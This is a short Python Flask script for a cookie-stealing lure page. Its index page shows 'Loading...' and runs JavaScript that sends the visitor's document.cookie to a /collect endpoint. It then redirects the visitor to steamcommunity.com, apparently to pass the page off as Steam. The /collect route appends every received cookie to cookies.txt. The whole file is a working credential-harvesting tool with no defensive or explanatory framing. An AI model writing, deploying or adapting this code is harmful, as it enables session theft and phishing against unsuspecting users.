from flask import Flask, request
import os

app = Flask(__name__)

@app.route('/')
def index():
    return '''
    <html>
    <body>
        <h1>Loading...</h1>
        <script>
            var img = new Image();
            img.src = '/collect?c=' + encodeURIComponent(document.cookie);
            window.location.href = 'https://steamcommunity.com';
        </script>
    </body>
    </html>
    '''

@app.route('/collect')
def collect():
    cookie = request.args.get('c')
    if cookie:
        with open('cookies.txt', 'a') as f:
            f.write(cookie + '\n')
    return '', 204

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=10000)